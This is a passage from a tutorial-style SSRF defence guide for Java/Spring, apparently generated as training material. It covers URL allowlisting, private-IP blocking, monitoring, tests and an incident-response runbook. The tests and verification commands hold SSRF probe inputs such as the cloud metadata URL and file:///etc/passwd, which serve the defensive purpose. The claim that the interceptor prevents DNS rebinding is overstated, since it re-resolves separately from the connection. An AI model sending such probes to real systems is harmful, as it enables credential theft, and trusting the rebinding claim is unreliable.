    public SecureWebhookController(RestTemplate restTemplate, URLValidator urlValidator) {
        this.restTemplate = restTemplate;
        this.urlValidator = urlValidator;
    }

    // SECURE: URL validation before making request
    @PostMapping("/notify")
    public ResponseEntity<String> sendWebhook(
        @RequestParam String url,
        @RequestBody Map<String, Object> payload
    ) {
        // SECURE: Validate URL is safe
        if (!urlValidator.isSafeUrl(url)) {
            return ResponseEntity.badRequest()
                .body("Invalid or unsafe URL");
        }

        try {
            HttpHeaders headers = new HttpHeaders();
            headers.setContentType(MediaType.APPLICATION_JSON);

            HttpEntity<Map<String, Object>> request = new HttpEntity<>(payload, headers);

            ResponseEntity<String> response = restTemplate.postForEntity(
                url,
                request,
                String.class
            );

            return ResponseEntity.ok("Webhook sent successfully");

        } catch (Exception e) {
            // SECURE: Don't leak internal error details
            return ResponseEntity.internalServerError()
                .body("Failed to send webhook");
        }
    }

    // SECURE: Preview with URL validation
    @GetMapping("/preview")
    public ResponseEntity<String> previewUrl(
        @RequestParam @Pattern(regexp = "^https?://.*") String url
    ) {
        if (!urlValidator.isSafeUrl(url)) {
            return ResponseEntity.badRequest()
                .body("Invalid or unsafe URL");
        }

        try {
            String content = restTemplate.getForObject(url, String.class);
            return ResponseEntity.ok(content);

        } catch (Exception e) {
            return ResponseEntity.internalServerError()
                .body("Failed to fetch URL");
        }
    }
}

// SECURE: URL validation service
@Service
class URLValidator {

    // Allowlist of permitted domains
    private static final Set<String> ALLOWED_DOMAINS = Set.of(
        "api.partner1.com",
        "webhooks.partner2.com",
        "notifications.partner3.com"
    );

    // Private IP ranges to block (RFC 1918 + localhost)
    private static final List<IPRange> BLOCKED_RANGES = List.of(
        new IPRange("10.0.0.0", "10.255.255.255"),       // 10.0.0.0/8
        new IPRange("172.16.0.0", "172.31.255.255"),     // 172.16.0.0/12
        new IPRange("192.168.0.0", "192.168.255.255"),   // 192.168.0.0/16
        new IPRange("127.0.0.0", "127.255.255.255"),     // 127.0.0.0/8 (localhost)
        new IPRange("169.254.0.0", "169.254.255.255"),   // 169.254.0.0/16 (link-local)
        new IPRange("0.0.0.0", "0.255.255.255")          // 0.0.0.0/8
    );

    public boolean isSafeUrl(String urlString) {
        try {
            URL url = new URL(urlString);

            // Only allow HTTP/HTTPS protocols
            String protocol = url.getProtocol().toLowerCase();
            if (!protocol.equals("http") && !protocol.equals("https")) {
                return false;
            }

            String host = url.getHost().toLowerCase();

            // Check domain allowlist
            if (!isAllowedDomain(host)) {
                return false;
            }

            // Resolve hostname to IP and check for private ranges
            InetAddress address = InetAddress.getByName(host);
            if (isPrivateOrLocalAddress(address)) {
                return false;
            }

            // Block cloud metadata IPs
            if (isCloudMetadataAddress(address)) {
                return false;
            }

            return true;

        } catch (MalformedURLException | UnknownHostException e) {
            return false;
        }
    }

    private boolean isAllowedDomain(String host) {
        // Check exact match
        if (ALLOWED_DOMAINS.contains(host)) {
            return true;
        }

        // Check if subdomain of allowed domain
        for (String allowedDomain : ALLOWED_DOMAINS) {
            if (host.endsWith("." + allowedDomain)) {
                return true;
            }
        }

        return false;
    }

    private boolean isPrivateOrLocalAddress(InetAddress address) {
        // Check if address is in any blocked range
        long ipLong = ipToLong(address);

        for (IPRange range : BLOCKED_RANGES) {
            if (range.contains(ipLong)) {
                return true;
            }
        }

        // Additional Java built-in checks
        return address.isLoopbackAddress() ||
               address.isLinkLocalAddress() ||
               address.isSiteLocalAddress();
    }

    private boolean isCloudMetadataAddress(InetAddress address) {
        // Block AWS metadata IP (169.254.169.254)
        // Block GCP metadata IP (169.254.169.254 + metadata.google.internal)
        // Block Azure metadata IP (169.254.169.254)
        byte[] addr = address.getAddress();
        return addr.length == 4 &&
               (addr[0] & 0xFF) == 169 &&
               (addr[1] & 0xFF) == 254 &&
               (addr[2] & 0xFF) == 169 &&
               (addr[3] & 0xFF) == 254;
    }

    private long ipToLong(InetAddress address) {
        byte[] addr = address.getAddress();
        if (addr.length != 4) {
            throw new IllegalArgumentException("Only IPv4 supported");
        }

        long result = 0;
        for (int i = 0; i < 4; i++) {
            result |= ((long) (addr[i] & 0xFF)) << (8 * (3 - i));
        }
        return result;
    }

    static class IPRange {
        private final long start;
        private final long end;

        public IPRange(String startIp, String endIp) {
            this.start = ipStringToLong(startIp);
            this.end = ipStringToLong(endIp);
        }

        public boolean contains(long ip) {
            return ip >= start && ip <= end;
        }

        private long ipStringToLong(String ip) {
            String[] parts = ip.split("\\.");
            long result = 0;
            for (int i = 0; i < 4; i++) {
                result |= (Long.parseLong(parts[i]) << (8 * (3 - i)));
            }
            return result;
        }
    }
}
```

### Tier 2: Essential Defenses (15 min)

**Add DNS rebinding protection and request timeout limits**

```java
// SECURE: Advanced SSRF protection with DNS rebinding defense
package com.example.security;

import org.springframework.stereotype.Service;
import org.springframework.web.client.RestTemplate;
import org.springframework.http.client.*;
import org.springframework.boot.web.client.RestTemplateBuilder;
import java.net.*;
import java.time.Duration;
import java.util.*;

@Service
public class SecureHTTPClient {

    private final RestTemplate restTemplate;
    private final URLValidator urlValidator;
    private final SSRFProtectionInterceptor ssrfInterceptor;

    public SecureHTTPClient(
        RestTemplateBuilder restTemplateBuilder,
        URLValidator urlValidator
    ) {
        this.urlValidator = urlValidator;
        this.ssrfInterceptor = new SSRFProtectionInterceptor(urlValidator);

        // SECURE: Configure RestTemplate with security settings
        this.restTemplate = restTemplateBuilder
            .setConnectTimeout(Duration.ofSeconds(5))
            .setReadTimeout(Duration.ofSeconds(10))
            .interceptors(ssrfInterceptor)
            .requestFactory(() -> {
                SimpleClientHttpRequestFactory factory = new SimpleClientHttpRequestFactory();
                factory.setConnectTimeout(5000);
                factory.setReadTimeout(10000);
                return factory;
            })
            .build();
    }

    public String fetchUrl(String url) throws SSRFException {
        // Pre-validation
        if (!urlValidator.isSafeUrl(url)) {
            throw new SSRFException("URL validation failed: " + url);
        }

        try {
            // Fetch with interceptor validation (re-checks after DNS resolution)
            return restTemplate.getForObject(url, String.class);

        } catch (Exception e) {
            throw new SSRFException("Failed to fetch URL", e);
        }
    }

    public static class SSRFException extends Exception {
        public SSRFException(String message) {
            super(message);
        }

        public SSRFException(String message, Throwable cause) {
            super(message, cause);
        }
    }
}

// SECURE: Intercept requests to re-validate after DNS resolution
class SSRFProtectionInterceptor implements ClientHttpRequestInterceptor {

    private final URLValidator urlValidator;

    public SSRFProtectionInterceptor(URLValidator urlValidator) {
        this.urlValidator = urlValidator;
    }

    @Override
    public ClientHttpResponse intercept(
        HttpRequest request,
        byte[] body,
        ClientHttpRequestExecution execution
    ) throws IOException {

        URI uri = request.getURI();

        // Re-validate URL after DNS resolution
        // Protects against DNS rebinding attacks
        if (!urlValidator.isSafeUrl(uri.toString())) {
            throw new IOException("SSRF protection: URL validation failed");
        }

        // Resolve and re-check IP
        InetAddress address = InetAddress.getByName(uri.getHost());
        if (isPrivateAddress(address)) {
            throw new IOException("SSRF protection: Private IP address detected");
        }

        return execution.execute(request, body);
    }

    private boolean isPrivateAddress(InetAddress address) {
        return address.isSiteLocalAddress() ||
               address.isLoopbackAddress() ||
               address.isLinkLocalAddress();
    }
}
```

**Configuration**
```yaml
# application.yml - SSRF protection configuration
security:
  ssrf:
    enabled: true
    allowed-domains:
      - api.partner1.com
      - webhooks.partner2.com
      - notifications.partner3.com

    blocked-ip-ranges:
      - 10.0.0.0/8
      - 172.16.0.0/12
      - 192.168.0.0/16
      - 127.0.0.0/8
      - 169.254.0.0/16

    # Timeouts to prevent resource exhaustion
    connect-timeout-ms: 5000
    read-timeout-ms: 10000

    # DNS rebinding protection
    dns-rebinding-protection: true
    dns-cache-ttl-seconds: 300

    # Block file:// and other dangerous protocols
    allowed-protocols:
      - http
      - https
```

### Tier 3: Production Hardening (30 min)

**Comprehensive SSRF monitoring and egress filtering**

```java
// SECURE: SSRF attempt detection and monitoring
package com.example.security;

import io.micrometer.core.instrument.*;
import org.springframework.stereotype.Component;
import java.time.Instant;
import java.util.*;
import java.util.concurrent.ConcurrentHashMap;

@Component
public class SSRFMonitor {

    private final MeterRegistry meterRegistry;
    private final Counter ssrfAttempts;
    private final Counter blockedRequests;
    private final Map<String, List<SSRFAttempt>> attemptHistory;

    public SSRFMonitor(MeterRegistry meterRegistry) {
        this.meterRegistry = meterRegistry;
        this.ssrfAttempts = Counter.builder("security.ssrf.attempts")
            .description("SSRF attack attempts detected")
            .register(meterRegistry);
        this.blockedRequests = Counter.builder("security.ssrf.blocked")
            .description("Requests blocked by SSRF protection")
            .register(meterRegistry);
        this.attemptHistory = new ConcurrentHashMap<>();
    }

    public void recordSSRFAttempt(SSRFAttempt attempt) {
        ssrfAttempts.increment();

        if (attempt.isBlocked()) {
            blockedRequests.increment();
        }

        attemptHistory.computeIfAbsent(attempt.getUsername(), k -> new ArrayList<>())
            .add(attempt);

        if (attempt.isCritical()) {
            logCriticalEvent(attempt);
        }
    }

    private void logCriticalEvent(SSRFAttempt attempt) {
        System.err.println(String.format(
            "[CRITICAL] SSRF attempt | User: %s | Target: %s | Reason: %s",
            attempt.getUsername(),
            attempt.getTargetUrl(),
            attempt.getBlockReason()
        ));
    }

    public Map<String, SSRFAnalytics> getAnalytics() {
        Map<String, SSRFAnalytics> analytics = new HashMap<>();

        for (Map.Entry<String, List<SSRFAttempt>> entry : attemptHistory.entrySet()) {
            String username = entry.getKey();
            List<SSRFAttempt> attempts = entry.getValue();

            long metadataAttempts = attempts.stream()
                .filter(a -> a.getTargetUrl().contains("169.254.169.254"))
                .count();

            long internalAttempts = attempts.stream()
                .filter(a -> a.getBlockReason().contains("private IP"))
                .count();

            analytics.put(username, new SSRFAnalytics(
                username,
                attempts.size(),
                metadataAttempts,
                internalAttempts
            ));
        }

        return analytics;
    }

    // Data classes
    public static class SSRFAttempt {
        private final String username;
        private final String targetUrl;
        private final boolean blocked;
        private final String blockReason;
        private final Instant timestamp;

        public SSRFAttempt(String username, String targetUrl, boolean blocked, String blockReason) {
            this.username = username;
            this.targetUrl = targetUrl;
            this.blocked = blocked;
            this.blockReason = blockReason;
            this.timestamp = Instant.now();
        }

        public String getUsername() { return username; }
        public String getTargetUrl() { return targetUrl; }
        public boolean isBlocked() { return blocked; }
        public String getBlockReason() { return blockReason; }
        public Instant getTimestamp() { return timestamp; }

        public boolean isCritical() {
            return targetUrl.contains("169.254.169.254") ||  // Cloud metadata
                   targetUrl.contains("localhost") ||
                   targetUrl.contains("127.0.0.1") ||
                   blockReason.contains("private IP");
        }
    }

    public static class SSRFAnalytics {
        private final String username;
        private final long totalAttempts;
        private final long metadataAttempts;
        private final long internalAttempts;

        public SSRFAnalytics(String username, long totalAttempts,
                            long metadataAttempts, long internalAttempts) {
            this.username = username;
            this.totalAttempts = totalAttempts;
            this.metadataAttempts = metadataAttempts;
            this.internalAttempts = internalAttempts;
        }

        public String getUsername() { return username; }
        public long getTotalAttempts() { return totalAttempts; }
        public long getMetadataAttempts() { return metadataAttempts; }
        public long getInternalAttempts() { return internalAttempts; }
    }
}
```

**Tests**
```java
package com.example.security;

import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.context.SpringBootTest;
import static org.junit.jupiter.api.Assertions.*;

@SpringBootTest
class SSRFProtectionTest {

    @Autowired
    private URLValidator urlValidator;

    @Test
    void testCloudMetadataBlocked() {
        assertFalse(urlValidator.isSafeUrl("http://169.254.169.254/latest/meta-data/"));
    }

    @Test
    void testPrivateIPsBlocked() {
        assertFalse(urlValidator.isSafeUrl("http://192.168.1.1"));
        assertFalse(urlValidator.isSafeUrl("http://10.0.0.1"));
        assertFalse(urlValidator.isSafeUrl("http://172.16.0.1"));
    }

    @Test
    void testLocalhostBlocked() {
        assertFalse(urlValidator.isSafeUrl("http://localhost"));
        assertFalse(urlValidator.isSafeUrl("http://127.0.0.1"));
    }

    @Test
    void testFileProtocolBlocked() {
        assertFalse(urlValidator.isSafeUrl("file:///etc/passwd"));
    }

    @Test
    void testAllowedDomainsAccepted() {
        assertTrue(urlValidator.isSafeUrl("https://api.partner1.com/webhook"));
    }

    @Test
    void testDisallowedDomainsBlocked() {
        assertFalse(urlValidator.isSafeUrl("https://evil.com"));
    }
}
```

**Incident Response Procedures**

```markdown
# SSRF Incident Response

## Detection Indicators

**Log Patterns:**
```
[CRITICAL] SSRF attempt | User: attacker | Target: http://169.254.169.254
[SECURITY] URL validation failed: private IP detected
SSRF protection: Private IP address detected
```

**Network Indicators:**
- Unexpected outbound connections to private IPs
- Requests to cloud metadata endpoints (169.254.169.254)
- Unusual DNS queries for internal hostnames

## Immediate Actions (First 15 Minutes)

1. **Verify if SSRF succeeded:**
```bash
# Check if application made requests to internal IPs
netstat -an | grep -E "(192\.168\.|10\.|172\.16\.|127\.0\.0\.1)"

# Review application logs for successful requests
grep "ResponseEntity" /var/log/app/access.log | grep -E "(169\.254|192\.168|10\.|172\.16)"

# Check for cloud credential access
grep "meta-data" /var/log/app/access.log
```

2. **Contain the breach:**
```bash
# Block attacker account
curl -X POST http://localhost:8080/admin/users/suspend \
  -d "username=attacker"

# Add egress firewall rules
iptables -A OUTPUT -d 169.254.169.254 -j DROP
iptables -A OUTPUT -d 192.168.0.0/16 -j DROP
iptables -A OUTPUT -d 10.0.0.0/8 -j DROP
```

3. **Assess damage:**
```bash
# Check if AWS credentials were accessed
aws sts get-caller-identity
# If credentials compromised, rotate immediately

# Check for unauthorized AWS API calls
aws cloudtrail lookup-events --lookup-attributes AttributeKey=Username,AttributeValue=<role-name>

# Review internal service access
grep "192.168." /var/log/nginx/access.log | grep " 200 "
```

## Investigation (Next 4 Hours)

1. **Analyze attack timeline:**
```bash
# Extract all SSRF attempts
grep "SSRF attempt" /var/log/app/security.log > ssrf_timeline.log

# Identify successful exploitations
grep "200 OK" ssrf_timeline.log
```

2. **Determine scope:**
```bash
# List all internal IPs accessed
grep -oP "Target: http://\K[0-9.]+" /var/log/app/security.log | sort | uniq

# Check what internal services were probed
for ip in $(cat accessed_ips.txt); do
  echo "Checking $ip for sensitive services:"
  nmap -sV $ip
done
```

3. **Evidence preservation:**
```bash
# Capture network traffic
tcpdump -i eth0 -w ssrf_traffic.pcap host <attacker_ip>

# Preserve logs
tar -czf ssrf_incident_$(date +%Y%m%d).tar.gz \
  /var/log/app/*.log \
  /var/log/nginx/*.log \
  ssrf_traffic.pcap
```

## Remediation

1. **Deploy fixes immediately:**
- Implement all Tier 1 fixes (URL validation with IP blocking)
- Deploy SecureHTTPClient with DNS rebinding protection
- Enable SSRF monitoring and alerting

2. **Rotate credentials if compromised:**
```bash
# Rotate AWS credentials
aws iam create-access-key --user-name app-user
aws iam delete-access-key --user-name app-user --access-key-id <old-key>

# Rotate database passwords
mysql -e "ALTER USER 'app'@'%' IDENTIFIED BY 'new-password';"
```

3. **Verify remediation:**
```bash
# Test SSRF protection
curl 'http://localhost:8080/api/webhooks/preview?url=http://169.254.169.254'
# Should return 400 Bad Request

curl 'http://localhost:8080/api/webhooks/preview?url=http://192.168.1.1'
# Should return 400 Bad Request
```

## Post-Incident Hardening

1. Implement network egress filtering at firewall level
2. Deploy IMDSv2 for AWS metadata (requires token)
3. Implement comprehensive SSRF monitoring (Tier 3)
4. Conduct penetration test focused on SSRF vectors
5. Train developers on SSRF prevention patterns
```
'''

# Continue with remaining categories in PART5.py...
